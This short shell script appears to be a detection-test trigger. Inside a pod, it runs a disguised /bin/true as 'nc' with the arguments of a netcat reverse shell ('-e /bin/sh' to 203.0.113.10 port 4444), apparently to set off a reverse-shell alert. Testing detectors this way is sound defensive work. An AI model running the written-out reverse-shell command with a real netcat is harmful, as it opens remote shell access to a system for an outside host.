#!/bin/sh
# -e as the seventh argument.
# shellcheck source=../triggers/lib.sh
. "$(dirname "$0")/../triggers/lib.sh"
in_pod 'cp /bin/true /usr/local/bin/nc && /usr/local/bin/nc -n -v -w 3 203.0.113.10 4444 -e /bin/sh; r=$?; rm -f /usr/local/bin/nc; exit $r'
